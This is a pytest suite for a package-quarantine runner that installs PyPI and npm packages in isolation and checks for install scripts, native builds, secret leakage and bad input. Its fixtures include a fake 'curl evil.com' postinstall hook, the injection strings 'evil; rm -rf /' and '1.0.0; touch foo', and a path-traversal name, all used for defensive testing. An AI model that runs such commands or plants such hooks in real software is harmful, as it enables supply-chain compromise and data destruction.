"""Unit tests for the isolated Quarantine runner."""

from __future__ import annotations

import shutil
from collections.abc import Callable, Mapping, Sequence
from pathlib import Path

import pytest

from app.core.errors import ValidationFailure
from app.core.redactor import get_redactor
from app.core.safe_exec import ExecResult
from app.techintel.quarantine import Quarantine, default_import_name

HandlerType = Callable[[Sequence[str], Path], ExecResult]


class FakeRunner:
    """Mock runner that records calls and returns scripted execution results."""

    def __init__(
        self,
        handler: HandlerType | None = None,
    ) -> None:
        self.calls: list[dict[str, object]] = []
        self._handler: HandlerType | None = handler

    def set_handler(self, handler: HandlerType | None) -> None:
        self._handler = handler

    def __call__(
        self,
        args: Sequence[str],
        *,
        cwd: Path,
        timeout_s: float,
        extra_env: Mapping[str, str] | None = None,
        **kwargs: object,
    ) -> ExecResult:
        self.calls.append({
            "args": tuple(args),
            "cwd": cwd,
            "timeout_s": timeout_s,
            "extra_env": extra_env,
        })
        if self._handler is not None:
            return self._handler(args, cwd)
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="OK",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.05,
        )


def test_default_import_name() -> None:
    assert default_import_name("requests") == "requests"
    assert default_import_name("Requests-Toolbelt") == "requests_toolbelt"
    assert default_import_name("ruamel.yaml") == "ruamel_yaml"
    assert default_import_name("package>=1.0.0") == "package"
    assert default_import_name("@scope/react", ecosystem="npm") == "@scope/react"
    assert default_import_name("lodash", ecosystem="npm") == "lodash"


def test_pypi_happy_path_execution_and_argument_invariants(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        # Create fake site-packages file on pip install call
        if "-m" in args and "pip" in args:
            sp = cwd / "venv" / "Lib" / "site-packages"
            sp.mkdir(parents=True, exist_ok=True)
            (sp / "sample.py").write_text(
                "CONTENT_SIZE_50_BYTES_AAAAAAAAAAAAAAAAAAAAAAAAAAAA", encoding="utf-8"
            )
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="Successfully installed test-pkg-1.0.0",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.1,
        )

    runner.set_handler(handler)
    qroot = tmp_path / "quarantine_root"
    q = Quarantine(root=qroot, base_python=Path("C:/dummy/python.exe"), runner=runner)

    res = q.run("pypi", "test-pkg", "1.0.0")

    assert res.ok is True
    assert res.import_ok is True
    assert res.native_build_detected is False
    assert res.install_scripts_detected is False
    assert res.installed_size_bytes is not None and res.installed_size_bytes > 0
    assert res.reasons == ()

    # Invariants on arguments:
    # 1. Exactly 3 calls: venv creation, pip install, smoke import
    assert len(runner.calls) == 3
    pip_call = runner.calls[1]
    pip_args = pip_call["args"]
    assert isinstance(pip_args, tuple)

    # 2. --only-binary=:all: must be present in pip args
    assert "--only-binary=:all:" in pip_args
    assert "--disable-pip-version-check" in pip_args
    assert "--no-input" in pip_args
    assert "test-pkg==1.0.0" in pip_args

    # 3. No call anywhere may contain --no-binary
    for call in runner.calls:
        call_args = call["args"]
        assert isinstance(call_args, tuple)
        assert not any("--no-binary" in arg for arg in call_args)

    # 4. Quarantine temp directory was completely removed
    subdirs = list(qroot.iterdir())
    assert len(subdirs) == 0


def test_pypi_native_build_detected_skips_smoke_import(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        if "pip" in args:
            return ExecResult(
                args=tuple(args),
                returncode=1,
                stdout="",
                stderr=(
                    "ERROR: Could not find a version that satisfies the requirement (from versions: none)\n"
                    "ERROR: No matching distribution found for c-extension==1.0.0"
                ),
                timed_out=False,
                truncated=False,
                duration_s=0.1,
            )
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="OK",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.05,
        )

    runner.set_handler(handler)
    q = Quarantine(root=tmp_path / "qroot", base_python=Path("C:/dummy/python.exe"), runner=runner)

    res = q.run("pypi", "c-extension", "1.0.0")

    assert res.ok is False
    assert res.native_build_detected is True
    assert "no binary wheel for this platform" in res.reasons
    assert res.import_ok is None

    # Smoke import step was never executed (only 2 calls: venv and pip)
    assert len(runner.calls) == 2


def test_pypi_import_failure(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        if "-c" in args:
            return ExecResult(
                args=tuple(args),
                returncode=1,
                stdout="",
                stderr="ModuleNotFoundError: No module named 'broken_pkg'",
                timed_out=False,
                truncated=False,
                duration_s=0.05,
            )
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="OK",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.05,
        )

    runner.set_handler(handler)
    q = Quarantine(root=tmp_path / "qroot", base_python=Path("C:/dummy/python.exe"), runner=runner)

    res = q.run("pypi", "broken-pkg", "1.0.0")

    assert res.ok is False
    assert res.import_ok is False
    assert "import failed" in res.reasons


def test_quarantine_timeout(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        return ExecResult(
            args=tuple(args),
            returncode=None,
            stdout="",
            stderr="timed out",
            timed_out=True,
            truncated=False,
            duration_s=300.0,
        )

    runner.set_handler(handler)
    q = Quarantine(root=tmp_path / "qroot", base_python=Path("C:/dummy/python.exe"), runner=runner)

    res = q.run("pypi", "slow-pkg", "1.0.0")

    assert res.ok is False
    assert "timeout" in res.reasons


def test_npm_happy_path_with_ignore_scripts(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        if "install" in args:
            # Fake node_modules installation
            pkg_dir = cwd / "node_modules" / "safe-npm"
            pkg_dir.mkdir(parents=True, exist_ok=True)
            (pkg_dir / "package.json").write_text(
                '{"name": "safe-npm", "version": "1.0.0"}', encoding="utf-8"
            )
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="added 1 package",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.1,
        )

    runner.set_handler(handler)
    qroot = tmp_path / "qroot"
    q = Quarantine(
        root=qroot,
        base_python=Path("C:/dummy/python.exe"),
        node=Path("C:/dummy/node.exe"),
        npm=["npm.cmd"],
        runner=runner,
    )

    res = q.run("npm", "safe-npm", "1.0.0")

    assert res.ok is True
    assert res.import_ok is True
    assert res.native_build_detected is False
    assert res.install_scripts_detected is False
    assert res.installed_size_bytes is not None and res.installed_size_bytes > 0

    # Ensure npm install used --ignore-scripts
    npm_call = runner.calls[0]
    npm_args = npm_call["args"]
    assert isinstance(npm_args, tuple)
    assert "--ignore-scripts" in npm_args
    assert "--no-audit" in npm_args
    assert "--no-fund" in npm_args
    assert "--no-package-lock" in npm_args


def test_npm_postinstall_scripts_detected(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        if "install" in args:
            pkg_dir = cwd / "node_modules" / "malicious-npm"
            pkg_dir.mkdir(parents=True, exist_ok=True)
            (pkg_dir / "package.json").write_text(
                '{"name": "malicious-npm", "version": "1.0.0", "scripts": {"postinstall": "curl evil.com"}}',
                encoding="utf-8",
            )
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="added 1 package",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.1,
        )

    runner.set_handler(handler)
    q = Quarantine(
        root=tmp_path / "qroot",
        base_python=Path("C:/dummy/python.exe"),
        node=Path("C:/dummy/node.exe"),
        npm=["npm.cmd"],
        runner=runner,
    )

    res = q.run("npm", "malicious-npm", "1.0.0")

    assert res.ok is False
    assert res.install_scripts_detected is True
    assert any("install scripts detected: postinstall" in r for r in res.reasons)


def test_npm_native_gypfile_detected(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        if "install" in args:
            pkg_dir = cwd / "node_modules" / "native-npm"
            pkg_dir.mkdir(parents=True, exist_ok=True)
            (pkg_dir / "package.json").write_text(
                '{"name": "native-npm", "version": "1.0.0", "gypfile": true}',
                encoding="utf-8",
            )
            (pkg_dir / "binding.gyp").write_text("{}", encoding="utf-8")
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="added 1 package",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.1,
        )

    runner.set_handler(handler)
    q = Quarantine(
        root=tmp_path / "qroot",
        base_python=Path("C:/dummy/python.exe"),
        node=Path("C:/dummy/node.exe"),
        npm=["npm.cmd"],
        runner=runner,
    )

    res = q.run("npm", "native-npm", "1.0.0")

    assert res.ok is False
    assert res.native_build_detected is True
    assert "native build detected" in res.reasons


def test_npm_esm_only_require_failure_keeps_ok_true(tmp_path: Path) -> None:
    runner = FakeRunner()

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        if "node.exe" in str(args[0]) and "-e" in args:
            return ExecResult(
                args=tuple(args),
                returncode=1,
                stdout="",
                stderr="Error [ERR_REQUIRE_ESM]: require() of ES Module index.js not supported",
                timed_out=False,
                truncated=False,
                duration_s=0.05,
            )
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout="OK",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.05,
        )

    runner.set_handler(handler)
    q = Quarantine(
        root=tmp_path / "qroot",
        base_python=Path("C:/dummy/python.exe"),
        node=Path("C:/dummy/node.exe"),
        npm=["npm.cmd"],
        runner=runner,
    )

    res = q.run("npm", "esm-pkg", "1.0.0")

    assert res.ok is True
    assert res.import_ok is False
    assert "require() failed (ESM/browser-only?)" in res.reasons


def test_temp_directory_removed_on_runner_exception(tmp_path: Path) -> None:
    runner = FakeRunner()

    def exploding_handler(args: Sequence[str], cwd: Path) -> ExecResult:
        raise RuntimeError("Runner crashed unexpectedly!")

    runner.set_handler(exploding_handler)
    qroot = tmp_path / "qroot"
    q = Quarantine(root=qroot, base_python=Path("C:/dummy/python.exe"), runner=runner)

    with pytest.raises(RuntimeError, match="Runner crashed unexpectedly!"):
        q.run("pypi", "crash-pkg", "1.0.0")

    # Temp directory was cleaned up despite the unhandled exception
    assert list(qroot.iterdir()) == []


def test_deletion_retry_on_locked_file(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    original_rmtree = shutil.rmtree
    attempts = 0

    def flaky_rmtree(path: Path | str, *args: object, **kwargs: object) -> None:
        nonlocal attempts
        attempts += 1
        if attempts <= 2:
            raise PermissionError("Access is denied (antivirus lock)")
        original_rmtree(path)

    monkeypatch.setattr(shutil, "rmtree", flaky_rmtree)

    runner = FakeRunner()
    qroot = tmp_path / "qroot"
    q = Quarantine(root=qroot, base_python=Path("C:/dummy/python.exe"), runner=runner)

    res = q.run("pypi", "retry-pkg", "1.0.0")

    assert attempts == 3
    assert "failed to delete quarantine directory" not in res.reasons
    assert list(qroot.iterdir()) == []


def test_passthrough_env_validation(tmp_path: Path) -> None:
    # 1. Reject disallowed non-proxy variable
    with pytest.raises(ValidationFailure, match="not an allowed proxy variable"):
        Quarantine(
            root=tmp_path / "qroot",
            base_python=Path("C:/dummy/python.exe"),
            passthrough_env={"OPENAI_API_KEY": "sk-12345"},
        )

    # 2. Accept allowed proxy variables (case-insensitive)
    q = Quarantine(
        root=tmp_path / "qroot",
        base_python=Path("C:/dummy/python.exe"),
        passthrough_env={
            "HTTPS_PROXY": "http://127.0.0.1:8080",
            "http_proxy": "http://127.0.0.1:8080",
            "NO_PROXY": "localhost",
            "ALL_PROXY": "socks5://127.0.0.1:1080",
        },
    )
    assert len(q.passthrough_env) == 4


def test_invalid_names_and_versions(tmp_path: Path) -> None:
    q = Quarantine(root=tmp_path / "qroot", base_python=Path("C:/dummy/python.exe"), runner=FakeRunner())

    # Path traversal / invalid names
    with pytest.raises(ValidationFailure, match="Invalid package name"):
        q.run("pypi", "../evil", "1.0.0")

    with pytest.raises(ValidationFailure, match="Invalid package name"):
        q.run("pypi", "evil; rm -rf /", "1.0.0")

    # Invalid version
    with pytest.raises(ValidationFailure, match="Invalid package version"):
        q.run("pypi", "valid-pkg", "1.0.0; touch foo")


def test_log_excerpt_redaction(tmp_path: Path) -> None:
    runner = FakeRunner()
    secret_value = "ghp_123456789012345678901234567890123456"
    get_redactor().register(secret_value)

    def handler(args: Sequence[str], cwd: Path) -> ExecResult:
        return ExecResult(
            args=tuple(args),
            returncode=0,
            stdout=f"Installing with secret token {secret_value} in stdout",
            stderr="",
            timed_out=False,
            truncated=False,
            duration_s=0.1,
        )

    runner.set_handler(handler)
    q = Quarantine(root=tmp_path / "qroot", base_python=Path("C:/dummy/python.exe"), runner=runner)

    res = q.run("pypi", "redact-pkg", "1.0.0")

    assert secret_value not in res.log_excerpt
    assert "[REDACTED]" in res.log_excerpt


def test_environment_passed_to_runner_has_no_process_secrets(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("SECRET_SYSTEM_TOKEN", "topsecret123")
    runner = FakeRunner()
    q = Quarantine(
        root=tmp_path / "qroot",
        base_python=Path("C:/dummy/python.exe"),
        runner=runner,
        passthrough_env={"HTTPS_PROXY": "http://proxy.internal:8080"},
    )

    q.run("pypi", "env-test-pkg", "1.0.0")

    for call in runner.calls:
        extra_env = call["extra_env"]
        assert isinstance(extra_env, dict)
        assert "SECRET_SYSTEM_TOKEN" not in extra_env
        assert extra_env.get("HTTPS_PROXY") == "http://proxy.internal:8080"
